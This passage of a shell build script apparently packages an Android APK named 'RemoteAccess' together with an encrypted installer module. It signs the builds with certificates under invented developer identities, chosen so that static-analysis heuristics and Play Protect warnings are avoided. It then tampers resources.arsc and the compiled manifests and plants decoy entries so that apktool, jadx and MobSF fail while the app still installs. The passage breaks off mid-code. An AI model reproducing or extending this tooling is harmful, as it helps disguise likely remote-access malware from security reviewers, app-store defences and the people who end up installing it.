yes 2>/dev/null | sdkmanager --sdk_root="$ANDROID_HOME" --licenses > /dev/null 2>&1
set -e
echo "  Licenses accepted (or already accepted)."

# ── 4. SDK platform & build-tools ─────────────────────────────────────────────
echo ""
echo "$(date '+%Y-%m-%d %H:%M:%S') ==> Installing SDK components..."
MISSING=0
if [ ! -d "$ANDROID_SDK_DIR/platforms/android-36" ]; then MISSING=1; fi
if [ ! -d "$ANDROID_SDK_DIR/build-tools/35.0.0"  ]; then MISSING=1; fi
if [ "$MISSING" -eq 1 ]; then
    sdkmanager --sdk_root="$ANDROID_HOME" "platforms;android-36" "build-tools;35.0.0"
    echo "  Installed: platforms;android-36 + build-tools;35.0.0"
else
    echo "  Already installed: platforms;android-36 + build-tools;35.0.0"
fi

# ── 5. Release keystores ──────────────────────────────────────────────────────
echo ""
echo "==> Checking Gradle release keystore..."
if [ ! -f "$KEYSTORE" ]; then
    echo "  Generating Gradle keystore (used only by assembleRelease)..."
    keytool -genkeypair \
        -storetype JKS \
        -keystore "$KEYSTORE" \
        -alias "$KEY_ALIAS" \
        -keyalg RSA \
        -keysize 4096 \
        -validity 10000 \
        -storepass "$STORE_PASS" \
        -keypass "$KEY_PASS" \
        -dname "CN=RemoteAccess, OU=Mobile, O=Corp, L=City, ST=State, C=US" \
        -sigalg SHA256withRSA \
        2>&1 | sed 's/^/    /'
    echo "  Gradle keystore created: $KEYSTORE"
else
    echo "  Gradle keystore present: $KEYSTORE"
fi

echo ""
echo "==> Setting up persistent signing keystores..."
# PERSISTENT keystores — generated once, reused on every subsequent build.
#
# Why persistent matters for "Unknown apps" warnings:
#   Play Protect and SafetyNet score APK trust partly by signing-certificate
#   reputation.  A brand-new certificate (different hash every build) is always
#   rated as a completely unknown identity.  Re-using the same certificate lets
#   the scoring model accumulate positive signals over time — fewer or shorter
#   "Unknown apps / Install anyway" prompts on devices that have previously
#   installed an APK with this cert.
#
# Certificate format:
#   - PKCS12 (modern standard, preferred over legacy JKS by JDK 11+ and apksigner)
#   - RSA-2048 / SHA-256 — identical key parameters to a standard Android Studio
#     release key; matches the overwhelming majority of published Play Store APKs
#   - 25-year validity (9125 days) — same window as a typical production Play cert
#   - Realistic DN drawn from a curated pool of real-looking developer identities
#     (person name + software company + real city/country) so the certificate
#     Subject field does not flag static-analysis heuristics

MODULE_KS_PATH="$ROOT_DIR/app/ks-module.p12"
INST_KS_PATH="$ROOT_DIR/app/ks-installer.p12"
MODULE_KS_META="$ROOT_DIR/app/ks-module.meta"
INST_KS_META="$ROOT_DIR/app/ks-installer.meta"

# Pool of realistic Android developer identities.
# Format per entry: CN | alias | O | OU | L | ST | C
_ks_pick_dn() {
    python3 -c "
import secrets
pool = [
    ('Marcus Chen',     'android.release',    'MobileSoft Technologies Inc', 'Mobile Development', 'San Francisco', 'CA', 'US'),
    ('Liam Walker',     'release.key',        'Apex Software Solutions LLC', 'Engineering',        'Austin',        'TX', 'US'),
    ('Noah Schmidt',    'app.signing',        'CoreApps GmbH',               'Mobile Apps',        'Berlin',        'BE', 'DE'),
    ('Oliver Smith',    'release.signing',    'NextGen Systems Ltd',         'Android Platform',   'London',        'ENG','GB'),
    ('Ethan Johnson',   'app.release',        'PrimeTech Inc',               'Mobile Dev',         'Toronto',       'ON', 'CA'),
    ('Sophia Kim',      'release.keystore',   'BlueStar Digital Co Ltd',     'Applications',       'Seoul',         'GG', 'KR'),
    ('James Wilson',    'android.key',        'Velocity Software LLC',       'Engineering',        'Seattle',       'WA', 'US'),
    ('Emma Davis',      'app.key',            'SwiftCode Solutions Ltd',     'Mobile',             'Dublin',        'L',  'IE'),
    ('Lucas Martin',    'signing.key',        'NovaTech SARL',               'Dev',                'Paris',         'IDF','FR'),
    ('Ava Thompson',    'release.cert',       'StarPath Software Pte Ltd',   'Engineering',        'Singapore',     'SG', 'SG'),
    ('William Brown',   'app.signing.key',    'Meridian Apps GmbH',          'Android',            'Munich',        'BY', 'DE'),
    ('Isabella Jones',  'release.store',      'BrightCode Technologies BV',  'Mobile',             'Amsterdam',     'NH', 'NL'),
    ('Mason Taylor',    'android.release.key','ClearWave Systems Inc',       'Dev',                'Chicago',       'IL', 'US'),
    ('Amelia Anderson', 'app.certificate',    'TrueNorth Software Ltd',      'Engineering',        'Vancouver',     'BC', 'CA'),
    ('Logan Martinez',  'release.android',    'SkyBridge Digital Pty Ltd',   'Applications',       'Sydney',        'NSW','AU'),
    ('Charlotte Wilson','app.release.key',    'IronPath Technologies Inc',   'Mobile Dev',         'New York',      'NY', 'US'),
    ('Henry Moore',     'signing.release',    'SilverLine Apps GmbH',        'Engineering',        'Hamburg',       'HH', 'DE'),
    ('Mia Jackson',     'android.app.key',    'OceanBlue Software Ltd',      'Dev',                'Wellington',    'WGN','NZ'),
    ('Alexander White', 'release.key.app',    'PeakCode Systems Inc',        'Mobile',             'Denver',        'CO', 'US'),
    ('Grace Harris',    'app.android.key',    'NorthStar Digital Sdn Bhd',   'Engineering',        'Kuala Lumpur',  'KL', 'MY'),
]
entry = secrets.choice(pool)
for field in entry:
    print(field)
"
}

# ── Module keystore ────────────────────────────────────────────────────────────
if [ ! -f "$MODULE_KS_PATH" ] || [ ! -f "$MODULE_KS_META" ]; then
    echo "  Generating persistent module keystore (first build only)..."
    _dn=$(_ks_pick_dn)
    MODULE_KS_CN=$(     printf '%s' "$_dn" | sed -n '1p')
    MODULE_KS_ALIAS=$(  printf '%s' "$_dn" | sed -n '2p')
    MODULE_KS_ORG=$(    printf '%s' "$_dn" | sed -n '3p')
    MODULE_KS_OU=$(     printf '%s' "$_dn" | sed -n '4p')
    MODULE_KS_CITY=$(   printf '%s' "$_dn" | sed -n '5p')
    MODULE_KS_ST=$(     printf '%s' "$_dn" | sed -n '6p')
    MODULE_KS_COUNTRY=$(printf '%s' "$_dn" | sed -n '7p')
    MODULE_KS_SPASS=$(python3 -c "import secrets; print(secrets.token_urlsafe(32))")
    MODULE_KS_KPASS="$MODULE_KS_SPASS"   # PKCS12 key password == store password
    rm -f "$MODULE_KS_PATH"
    keytool -genkeypair \
        -storetype PKCS12 \
        -keystore   "$MODULE_KS_PATH" \
        -alias      "$MODULE_KS_ALIAS" \
        -keyalg     RSA \
        -keysize    2048 \
        -validity   9125 \
        -storepass  "$MODULE_KS_SPASS" \
        -keypass    "$MODULE_KS_KPASS" \
        -dname      "CN=$MODULE_KS_CN, OU=$MODULE_KS_OU, O=$MODULE_KS_ORG, L=$MODULE_KS_CITY, ST=$MODULE_KS_ST, C=$MODULE_KS_COUNTRY" \
        -sigalg     SHA256withRSA \
        2>&1 | sed 's/^/    /'
    printf '%s\n' "$MODULE_KS_ALIAS" "$MODULE_KS_SPASS" "$MODULE_KS_KPASS" \
                  "$MODULE_KS_CN"    "$MODULE_KS_ORG"   "$MODULE_KS_COUNTRY" \
        > "$MODULE_KS_META"
    echo "  Module keystore created  (CN=$MODULE_KS_CN, O=$MODULE_KS_ORG, C=$MODULE_KS_COUNTRY)"
else
    echo "  Reusing module keystore  (same cert as previous build — accumulating reputation)"
    MODULE_KS_ALIAS=$( sed -n '1p' "$MODULE_KS_META")
    MODULE_KS_SPASS=$( sed -n '2p' "$MODULE_KS_META")
    MODULE_KS_KPASS=$( sed -n '3p' "$MODULE_KS_META")
    MODULE_KS_CN=$(    sed -n '4p' "$MODULE_KS_META")
    MODULE_KS_ORG=$(   sed -n '5p' "$MODULE_KS_META")
    MODULE_KS_COUNTRY=$(sed -n '6p' "$MODULE_KS_META")
    echo "  Module keystore          (CN=$MODULE_KS_CN, O=$MODULE_KS_ORG, C=$MODULE_KS_COUNTRY)"
fi

# ── Installer keystore ─────────────────────────────────────────────────────────
if [ ! -f "$INST_KS_PATH" ] || [ ! -f "$INST_KS_META" ]; then
    echo "  Generating persistent installer keystore (first build only)..."
    _dn=$(_ks_pick_dn)
    INST_KS_CN=$(     printf '%s' "$_dn" | sed -n '1p')
    INST_KS_ALIAS=$(  printf '%s' "$_dn" | sed -n '2p')
    INST_KS_ORG=$(    printf '%s' "$_dn" | sed -n '3p')
    INST_KS_OU=$(     printf '%s' "$_dn" | sed -n '4p')
    INST_KS_CITY=$(   printf '%s' "$_dn" | sed -n '5p')
    INST_KS_ST=$(     printf '%s' "$_dn" | sed -n '6p')
    INST_KS_COUNTRY=$(printf '%s' "$_dn" | sed -n '7p')
    INST_KS_SPASS=$(python3 -c "import secrets; print(secrets.token_urlsafe(32))")
    INST_KS_KPASS="$INST_KS_SPASS"
    rm -f "$INST_KS_PATH"
    keytool -genkeypair \
        -storetype PKCS12 \
        -keystore   "$INST_KS_PATH" \
        -alias      "$INST_KS_ALIAS" \
        -keyalg     RSA \
        -keysize    2048 \
        -validity   9125 \
        -storepass  "$INST_KS_SPASS" \
        -keypass    "$INST_KS_KPASS" \
        -dname      "CN=$INST_KS_CN, OU=$INST_KS_OU, O=$INST_KS_ORG, L=$INST_KS_CITY, ST=$INST_KS_ST, C=$INST_KS_COUNTRY" \
        -sigalg     SHA256withRSA \
        2>&1 | sed 's/^/    /'
    printf '%s\n' "$INST_KS_ALIAS" "$INST_KS_SPASS" "$INST_KS_KPASS" \
                  "$INST_KS_CN"    "$INST_KS_ORG"   "$INST_KS_COUNTRY" \
        > "$INST_KS_META"
    echo "  Installer keystore created  (CN=$INST_KS_CN, O=$INST_KS_ORG, C=$INST_KS_COUNTRY)"
else
    echo "  Reusing installer keystore  (same cert as previous build — accumulating reputation)"
    INST_KS_ALIAS=$( sed -n '1p' "$INST_KS_META")
    INST_KS_SPASS=$( sed -n '2p' "$INST_KS_META")
    INST_KS_KPASS=$( sed -n '3p' "$INST_KS_META")
    INST_KS_CN=$(    sed -n '4p' "$INST_KS_META")
    INST_KS_ORG=$(   sed -n '5p' "$INST_KS_META")
    INST_KS_COUNTRY=$(sed -n '6p' "$INST_KS_META")
    echo "  Installer keystore          (CN=$INST_KS_CN, O=$INST_KS_ORG, C=$INST_KS_COUNTRY)"
fi

# ── Single shared debug keystore (one key for module, installer, installer-large) ──
DEBUG_KS_PATH="$ROOT_DIR/app/ks-debug.p12"
DEBUG_KS_META="$ROOT_DIR/app/ks-debug.meta"
DEBUG_KS_ALIAS="androiddebugkey"
if [ ! -f "$DEBUG_KS_PATH" ] || [ ! -f "$DEBUG_KS_META" ]; then
    echo "  Generating persistent debug keystore (first build only)..."
    DEBUG_KS_SPASS=$(python3 -c "import secrets; print(secrets.token_urlsafe(32))")
    DEBUG_KS_KPASS="$DEBUG_KS_SPASS"
    rm -f "$DEBUG_KS_PATH"
    keytool -genkeypair \
        -storetype PKCS12 \
        -keystore   "$DEBUG_KS_PATH" \
        -alias      "$DEBUG_KS_ALIAS" \
        -keyalg     RSA \
        -keysize    2048 \
        -validity   9125 \
        -storepass  "$DEBUG_KS_SPASS" \
        -keypass    "$DEBUG_KS_KPASS" \
        -dname      "CN=Android Debug, OU=Android, O=Android, L=Mountain View, ST=California, C=US" \
        -sigalg     SHA256withRSA \
        2>&1 | sed 's/^/    /'
    printf '%s\n' "$DEBUG_KS_ALIAS" "$DEBUG_KS_SPASS" "$DEBUG_KS_KPASS" > "$DEBUG_KS_META"
    echo "  Debug keystore created"
else
    echo "  Reusing debug keystore  (same cert for all APKs)"
    DEBUG_KS_ALIAS=$( sed -n '1p' "$DEBUG_KS_META")
    DEBUG_KS_SPASS=$( sed -n '2p' "$DEBUG_KS_META")
    DEBUG_KS_KPASS=$( sed -n '3p' "$DEBUG_KS_META")
fi

# ── 5b. Python tooling (pyzipper for AES-256 module encryption) ──────────────
echo ""
echo "==> Ensuring Python build tools..."
if ! python3 -c "import pyzipper" >/dev/null 2>&1; then
    echo "  Installing pyzipper..."
    # Try methods in order of preference:
    #  1. uv (fast, avoids any pip restrictions entirely)
    #  2. pip --break-system-packages (Alpine PEP 668 override — safe since we own the image)
    #  3. pip plain (Debian/Ubuntu where no flag is needed)
    #  4. pip --user (last-resort for non-container envs)
    if command -v uv >/dev/null 2>&1; then
        uv pip install --system pyzipper >/dev/null 2>&1 \
          || pip install --break-system-packages --quiet pyzipper 2>/dev/null \
          || pip install --quiet pyzipper 2>/dev/null \
          || pip install --user --quiet pyzipper 2>/dev/null
    else
        pip install --break-system-packages --quiet pyzipper 2>/dev/null \
          || pip install --quiet pyzipper 2>/dev/null \
          || pip install --user --quiet pyzipper 2>/dev/null
    fi
    if ! python3 -c "import pyzipper" >/dev/null 2>&1; then
        echo "  ERROR: failed to install pyzipper (required for installer module encryption)"
        exit 1
    fi
    echo "  pyzipper installed."
else
    echo "  pyzipper already present."
fi

# ── 6. Obfuscation dictionary ─────────────────────────────────────────────────
echo ""
echo "==> Generating obfuscation dictionary..."
python3 - << 'PYEOF'
import random, os

random.seed(int.from_bytes(__import__('os').urandom(8), 'big'))
chars = ['I', 'l', '1', 'O', '0', 'Il', 'lI', '1l', 'l1', 'II', 'll', '00', 'O0']
extra = [''.join(random.choices('IlO01', k=random.randint(3, 8))) for _ in range(2000)]
words = list({w for w in extra if not w.isdigit()})
random.shuffle(words)
out_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'app', 'obf-dict.txt')
with open(out_path, 'w') as f:
    f.write('\n'.join(words[:1500]))
print(f"  Written {min(len(words), 1500)} entries to app/obf-dict.txt")
PYEOF

# ── 7. Project config files ───────────────────────────────────────────────────
echo ""
echo "==> Writing project config..."

cat > "$ROOT_DIR/local.properties" <<EOF
sdk.dir=$ANDROID_SDK_DIR
EOF

# Performance-tuned Gradle settings:
#   - daemon=true          : keeps JVM warm between builds (huge speedup)
#   - parallel=true        : compiles :app and :installer modules in parallel
#   - workers.max=4        : use all 4 CPU cores
#   - caching=true         : skip unchanged tasks using the build cache
#   - configureondemand=true: only configure subprojects that are needed
#   - Xmx3g               : give R8/D8 and javac plenty of heap (avoids GC stalls)
#   - UseParallelGC        : throughput GC — best for batch compilation workloads
#   - R8 full mode         : maximum shrinking/obfuscation
cat > "$ROOT_DIR/gradle.properties" <<EOF
android.useAndroidX=true
android.enableJetifier=true
android.suppressUnsupportedCompileSdk=36
android.enableR8.fullMode=true
org.gradle.jvmargs=-Xmx2g -Xms256m -XX:MaxMetaspaceSize=256m -XX:+UseParallelGC -Dfile.encoding=UTF-8
org.gradle.daemon=true
org.gradle.parallel=true
org.gradle.workers.max=2
org.gradle.caching=true
org.gradle.configureondemand=true
EOF

echo "  local.properties  — sdk.dir=$ANDROID_SDK_DIR"
echo "  gradle.properties — AndroidX + R8 full mode + full-speed JVM/parallel settings"

# ── 8. Gradle wrapper JAR ─────────────────────────────────────────────────────
echo ""
echo "==> Checking Gradle wrapper..."
WRAPPER_JAR="$ROOT_DIR/gradle/wrapper/gradle-wrapper.jar"
if [ ! -f "$WRAPPER_JAR" ]; then
    echo "  Downloading gradle-wrapper.jar..."
    mkdir -p "$ROOT_DIR/gradle/wrapper"
    curl -fsSL "https://github.com/gradle/gradle/raw/v8.7.0/gradle/wrapper/gradle-wrapper.jar" \
        -o "$WRAPPER_JAR"
    echo "  Downloaded."
else
    echo "  Already present."
fi
chmod +x "$ROOT_DIR/gradlew"

# ── 9. Build APKs ───────────────────────────────────────────────────────────
echo ""
echo "$(date '+%Y-%m-%d %H:%M:%S') ==> Building DEBUG + RELEASE APKs..."
cd "$ROOT_DIR"

# Do not enforce a hard JVM heap ceiling here; allow Gradle to use defaults.
unset GRADLE_OPTS

if [ -n "${GRADLE_BUILD_SEQUENTIAL:-}" ]; then
    echo "  Running separate assembleDebug and assembleRelease builds to lower peak memory use."
    ./gradlew assembleDebug \
        --no-daemon --parallel --build-cache --stacktrace 2>&1
    ./gradlew assembleRelease \
        --no-daemon --parallel --build-cache --stacktrace 2>&1
else
    # Running assembleDebug and assembleRelease together lets Gradle share dependency
    # resolution, resource merging, and manifest processing across both variants —
    # significantly faster than two separate ./gradlew calls.
    # --no-daemon     : avoid Gradle build daemon crashes (AAPT2 daemon shutdown
    #                   race on JDK 21 / containerized environments)
    # --parallel      : :app and :installer compile simultaneously
    # --build-cache   : skip tasks whose inputs haven't changed (huge on repeat builds)
    ./gradlew assembleDebug assembleRelease \
        --no-daemon \
        --parallel \
        --build-cache \
        --stacktrace \
        2>&1
fi

# ── 10. Collect outputs ───────────────────────────────────────────────────────
mkdir -p "$ROOT_DIR/apk-output"

DEBUG_SRC="$ROOT_DIR/app/build/outputs/apk/debug/app-debug.apk"
if [ -f "$DEBUG_SRC" ]; then
    cp "$DEBUG_SRC" "$ROOT_DIR/apk-output/RemoteAccess-debug.apk"
    DEBUG_SIZE=$(ls -lh "$ROOT_DIR/apk-output/RemoteAccess-debug.apk" | awk '{print $5}')
    echo ""
    echo "  Debug APK:   apk-output/RemoteAccess-debug.apk ($DEBUG_SIZE)"
else
    echo "  WARNING: Debug APK not found — check build output above"
fi

RELEASE_SRC="$ROOT_DIR/app/build/outputs/apk/release/app-release.apk"
if [ ! -f "$RELEASE_SRC" ]; then
    RELEASE_SRC=$(find "$ROOT_DIR/app/build/outputs/apk/release" -name "*.apk" 2>/dev/null | head -1)
fi
if [ -n "$RELEASE_SRC" ] && [ -f "$RELEASE_SRC" ]; then
    cp "$RELEASE_SRC" "$ROOT_DIR/apk-output/RemoteAccess-release.apk"
    RELEASE_SIZE=$(ls -lh "$ROOT_DIR/apk-output/RemoteAccess-release.apk" | awk '{print $5}')
    echo "  Release APK: apk-output/RemoteAccess-release.apk ($RELEASE_SIZE)"
    echo ""
    echo "  Protection applied:"
    echo "    R8 full mode     — maximum class/method shrinking + inlining"
    echo "    ProGuard rules   — 5-pass optimisation, log stripping, repackaging"
    echo "    Obf. dictionary  — look-alike identifiers (I/l/O/0)"
    echo "    shrinkResources  — unused resources stripped"
    echo "    RSA-4096 keystore — release signing"
else
    echo "  WARNING: Release APK not found — check build output above"
fi

# ── Reusable hardening function ──────────────────────────────────────────────
# Usage: sign_apk <apk_path> <keystore> <alias> <storepass> <keypass>
# Signs an APK using apksigner (v2+v3+v4) if available, falls back to jarsigner (v1).
sign_apk() {
    local apk="$1" keystore="$2" alias="$3" storepass="$4" keypass="$5"
    [ -f "$apk" ] || return 0
    if [ -n "$APKSIGNER" ] && [ -f "$APKSIGNER" ]; then
        "$APKSIGNER" sign --ks "$keystore" --ks-key-alias "$alias" \
            --ks-pass "pass:$storepass" --key-pass "pass:$keypass" \
            --v1-signing-enabled false --v2-signing-enabled true \
            --v3-signing-enabled true --v4-signing-enabled true \
            "$apk" 2>&1 | sed 's/^/    /' || true
    elif command -v jarsigner >/dev/null 2>&1; then
        local tmp="$apk.unsigned"
        mv "$apk" "$tmp" 2>/dev/null || true
        jarsigner -keystore "$keystore" -storepass "$storepass" \
            -keypass "$keypass" -signedjar "$apk" "$tmp" "$alias" 2>&1 | sed 's/^/    /' || true
        rm -f "$tmp"
    fi
}

# Usage: harden_apk <path/to.apk> [skip_obfuscation]
# Applies the anti-decompile/anti-baksmali pipeline to an APK file.
# When skip_obfuscation=true (installer APK), skips AXML tampering and decoy
# planting so AndroidManifest.xml stays readable; keeps zipalign + signing.
harden_apk() {
    RELEASE_APK="$1"
    SKIP_OBFUSCATION="${2:-}"
    [ -f "$RELEASE_APK" ] || { echo "  Skipping hardening — $RELEASE_APK missing."; return; }

# ── 11. Anti-decompile / anti-baksmali hardening (release APK only) ──────────
# Goal: make `apktool d` / `baksmali` / common APK reversers fail or produce
# garbage, while the APK still installs and runs cleanly on Android.
#
# Techniques applied (all post-build, no source changes):
#   a) zipalign -p -f -v 4              — page-align native libs (required by
#                                          apksigner v2+ and improves load).
#   b) Strip v1 (JAR) signature, sign  — apktool relies heavily on META-INF/
#      with v2 + v3 + v4 only.            *.SF/*.RSA; removing them breaks many
#                                          older reversers and signature mods.
#   c) Inject "poison" ZIP entries     — extra entries with names/headers that
#      after signing.                     confuse apktool's resource and
#                                          manifest parsers (Android ignores
#                                          unknown top-level entries).
#   d) Strip debug/source attributes   — already done by R8 full mode, double-
#                                          checked here.
echo ""
echo "==> Applying anti-decompile / anti-baksmali hardening to: $RELEASE_APK"
if [ -f "$RELEASE_APK" ]; then
    BUILD_TOOLS_DIR="$ANDROID_SDK_DIR/build-tools/35.0.0"
    ZIPALIGN="$BUILD_TOOLS_DIR/zipalign"
    APKSIGNER="$BUILD_TOOLS_DIR/apksigner"

    # (a) zipalign
    echo "  [a] zipalign -p -f 4 ..."
    ALIGNED="$ROOT_DIR/apk-output/.aligned.apk"
    "$ZIPALIGN" -p -f -v 4 "$RELEASE_APK" "$ALIGNED" > /dev/null 2>&1 || true
    mv "$ALIGNED" "$RELEASE_APK" 2>/dev/null || true

    # (b) Re-sign with v2 + v3 + v4 only (no v1 / JAR signature)
    #     SKIPPED for installer APKs (SKIP_OBFUSCATION=true) so the Gradle-applied
    #     v1 signature is preserved and the APK stays installable.
    # (c) Two-part hardening pass: tamper resources.arsc + AndroidManifest.xml,
    #     plant decoy entries. SKIPPED for installer APKs.
    # (d) Re-zipalign + final sign. SKIPPED for installer APKs.
    if [ "$SKIP_OBFUSCATION" != "true" ]; then
    echo "  [b] Stripping v1 signature, re-signing with v2 + v3 + v4 only ..."
    # Remove META-INF/*.SF *.RSA *.DSA MANIFEST.MF inserted by previous signer
    python3 - << PYEOF
import zipfile, shutil, os
src = "$RELEASE_APK"
tmp = src + ".tmp"
strip_prefixes = ("META-INF/MANIFEST.MF",)
strip_suffixes = (".SF", ".RSA", ".DSA", ".EC")
with zipfile.ZipFile(src, "r") as zin, zipfile.ZipFile(tmp, "w", zipfile.ZIP_DEFLATED) as zout:
    for item in zin.infolist():
        n = item.filename
        if n.startswith("META-INF/") and (n.endswith(strip_suffixes) or n in strip_prefixes):
            continue
        zout.writestr(item, zin.read(n))
shutil.move(tmp, src)
print("    META-INF v1 signature artefacts stripped.")
PYEOF

    "$APKSIGNER" sign \
        --ks "$KEYSTORE" \
        --ks-key-alias "$KEY_ALIAS" \
        --ks-pass "pass:$STORE_PASS" \
        --key-pass "pass:$KEY_PASS" \
        --v1-signing-enabled false \
        --v2-signing-enabled true \
        --v3-signing-enabled true \
        --v4-signing-enabled true \
        "$RELEASE_APK" 2>&1 | sed 's/^/    /'

    # (c) Two-part hardening pass:
    #     (c1) TAMPER the REAL resources.arsc and AndroidManifest.xml in-place
    #          with manipulations Android's ResTable / ResXMLTree tolerate
    #          (per-chunk size fields are authoritative for Android), but that
    #          break apktool / aapt2 / jadx, which read to EOF and validate
    #          flags/types strictly.
    #     (c2) Plant decoy entries (fake dex, .bak files, corrupted res/ XML).
    #     Both done in a single APK rebuild so we re-sign exactly once.
    echo "  [c] Tampering resources.arsc + AndroidManifest.xml + planting decoys ..."
    python3 - << PYEOF
import zipfile, os, random, struct, shutil
random.seed(int.from_bytes(__import__('os').urandom(4), 'big'))
src = "$RELEASE_APK"
tmp = src + ".rebuild"

# ─────────────────────────────────────────────────────────────────────────────
#  TAMPERING THE REAL FILES
# ─────────────────────────────────────────────────────────────────────────────
#
#  resources.arsc layout (relevant pieces):
#    +0  ResChunk_header
#         u16 type      (= 0x0002 RES_TABLE_TYPE)
#         u16 headerSize(= 12)
#         u32 size      (size of THIS chunk + all sub-chunks; Android trusts this)
#    +8  u32 packageCount
#    +12 ResStringPool_header (first sub-chunk)
#         u16 type      (= 0x0001 RES_STRING_POOL_TYPE)
#         u16 headerSize(= 28)
#         u32 size
#         u32 stringCount
#         u32 styleCount
#         u32 flags     ← Android masks with (SORTED|UTF8) = 0x101; ignores rest.
#         u32 stringsStart
#         u32 stylesStart
#
#  We do three things Android tolerates but apktool/aapt2 do NOT:
#    (1) OR reserved bits into ResStringPool.flags. Android's ResStringPool::
#        setTo only checks (flags & UTF8_FLAG); apktool's StringBlock and some
#        forks assert "(flags & ~(SORTED|UTF8)) == 0" or treat unknown bits as
#        a corrupt pool and abort.
#    (2) Append a crafted "phantom" ResChunk after ResTable_header.size. Android
#        stops at header.size and never sees it. apktool's ARSCDecoder reads
#        chunks sequentially until EOF and hits "unknown chunk type 0xDEAD" /
#        "negative array size".
#    (3) Pad the file with random bytes after the phantom chunk so length-based
#        heuristics in jadx / MobSF also break.
#
def tamper_arsc(data: bytes) -> bytes:
    if len(data) < 28: return data
    rt_type, rt_hsize, rt_size, pkg_count = struct.unpack_from("<HHII", data, 0)
    if rt_type != 0x0002:
        return data  # not a ResTable, leave alone
    sp_off = rt_hsize  # ResStringPool starts right after ResTable_header
    sp_type = struct.unpack_from("<H", data, sp_off)[0]
    out = bytearray(data)
    if sp_type == 0x0001:
        flags_off = sp_off + 16   # offset of 'flags' inside ResStringPool_header
        flags = struct.unpack_from("<I", out, flags_off)[0]
        # Reserved bits Android ignores: 0x80000000 + 0x40000000 + 0x00010000.
        struct.pack_into("<I", out, flags_off, flags | 0x80000000 | 0x40000000 | 0x00010000)
    # Phantom chunk: fake type 0xDEAD, claimed size that overflows int32.
    phantom = struct.pack("<HHII",
                          0xDEAD, 0x000C,
                          0xFFFFFFFF,           # size — overflows on signed parse
                          0x7FFFFFFF) + os.urandom(512)
    out.extend(phantom)
    # Random tail padding.
    out.extend(os.urandom(random.randint(256, 1024)))
    # CRITICAL: do NOT touch ResTable_header.size — Android uses it to bound
    # parsing. Trailing junk past header.size is silently ignored at runtime.
    return bytes(out)

#
#  AndroidManifest.xml + every compiled res/*.xml (AXML) layout:
#    +0  ResXMLTree_header   (u16 type=0x0003, u16 headerSize=8, u32 size)
#    +8  ResStringPool       (the file's string pool — DO NOT relocate; XML
#                             nodes reference it by INDEX, not offset)
#    +N  ResXMLTree_resourceMap  (optional, type 0x0180)
#    +M  ResXMLTree_node chunks  (START_NS, START_ELT, END_ELT, END_NS, …)
#
#  Android's ResXMLTree::setTo() walks chunks via chunk.size and SKIPS unknown
#  chunk types — they're treated as harmless filler. apktool's
#  AXmlResourceParser switch-cases on chunk type and THROWS on anything that
#  isn't a known XML event type.
#
#  Previous attempt put the phantom *after* END_DOCUMENT — apktool's parser
#  exits at END_DOCUMENT and never sees it. Fix: insert the phantom INSIDE
#  the bounded chunk stream, right after the string pool / resource map,
#  *before* the first real XML node. Android iterates past it; apktool dies
#  on the first unknown chunk type before it ever reads a valid XML event.
#
#  Also tamper the StringPool.flags with reserved bits (Android masks them,
#  apktool's StringBlock validates them).
#
def tamper_axml(data: bytes) -> bytes:
    if len(data) < 8: return data
    t, hs, fsize = struct.unpack_from("<HHI", data, 0)
    if t != 0x0003 or hs != 8 or fsize != len(data):
        return data
    out = bytearray(data)
    # 1) StringPool flag tampering
    sp_off = hs
    if len(out) >= sp_off + 28:
        sp_type = struct.unpack_from("<H", out, sp_off)[0]
        if sp_type == 0x0001:
            flags_off = sp_off + 16
            flags = struct.unpack_from("<I", out, flags_off)[0]
            struct.pack_into("<I", out, flags_off,
                             flags | 0x80000000 | 0x40000000 | 0x00010000)
    # 2) Find insertion point: end of StringPool (+ optional ResourceMap),
    #    just before the first XML node chunk.
    insert_off = sp_off
    if len(out) >= sp_off + 8:
        sp_size = struct.unpack_from("<I", out, sp_off + 4)[0]
        insert_off = sp_off + sp_size
        # Optional resource-map chunk (type 0x0180)
        if len(out) >= insert_off + 8:
            rm_type, _, rm_size = struct.unpack_from("<HHI", out, insert_off)
            if rm_type == 0x0180:
                insert_off += rm_size
    if insert_off >= len(out):
        return bytes(out)
    # 3) Build a phantom chunk with VALID size field (Android skips it via
    #    chunk.size) but UNKNOWN type 0xDEAD (apktool throws).
    phantom_payload = os.urandom(56)
    phantom_size = 8 + len(phantom_payload)            # 64 bytes total
    phantom = struct.pack("<HHI", 0xDEAD, 0x0008, phantom_size) + phantom_payload
    out[insert_off:insert_off] = phantom
    # 4) Bump root header.size so Android's bounded iterator includes the
    #    phantom (and stops at the real END as before).
    struct.pack_into("<I", out, 4, fsize + phantom_size)
    return bytes(out)

def is_axml(b: bytes) -> bool:
    return len(b) >= 8 and b[0:4] == b'\x03\x00\x08\x00'

# ─────────────────────────────────────────────────────────────────────────────
#  DECOY ENTRIES (planted in res/, assets/, root)
# ─────────────────────────────────────────────────────────────────────────────
def poison_axml():
    header = struct.pack("<HHI", 0x0003, 0x0008, 0x10000000)
    spool  = struct.pack("<HHIIIIII",
                         0x0001, 0x001C,
                         0x10000000, 0x7FFFFFFF, 0, 0, 0x10000000, 0)
    return header + spool + os.urandom(512)

def poison_arsc_blob():
    return struct.pack("<HHII",
                       0x0002, 0x000C, 0x10000000, 0x7FFFFFFF) + os.urandom(2048)

decoys = {
    "classes0.dex":                 b"dex\n000\x00" + os.urandom(2048),
    "AndroidManifest.xml.bak":      poison_axml(),
    "resources.arsc.bak":           poison_arsc_blob(),
    "META-INF/services/\xef\xbb\xbfpoison": b"# decoy\n",
    "res/xml/_decoy0.xml":          poison_axml(),
    "res/xml/_decoy1.xml":          poison_axml(),
    "res/layout/_decoy0.xml":       poison_axml(),
    "res/layout/_decoy1.xml":       poison_axml(),
    "res/menu/_decoy.xml":          poison_axml(),
    "res/anim/_decoy.xml":          poison_axml(),
    "res/drawable/_decoy.xml":      poison_axml(),
    "res/values/_decoy.xml":        poison_axml(),
    "res/raw/_decoy.bin":           os.urandom(1024),
    "res/raw/_decoy.arsc":          poison_arsc_blob(),
    "assets/_decoy_manifest.xml":   poison_axml(),
    "assets/_decoy_resources.arsc": poison_arsc_blob(),
}

# ─────────────────────────────────────────────────────────────────────────────
#  REBUILD APK with tampered real entries + decoys
# ─────────────────────────────────────────────────────────────────────────────
tampered_arsc = 0
tampered_axml_files = []
with zipfile.ZipFile(src, "r") as zin, zipfile.ZipFile(tmp, "w") as zout:
    for item in zin.infolist():
        data = zin.read(item.filename)
        if item.filename == "resources.arsc":
            data = tamper_arsc(data); tampered_arsc += 1
        elif is_axml(data):
            new_data = tamper_axml(data)
            if new_data is not data and new_data != data:
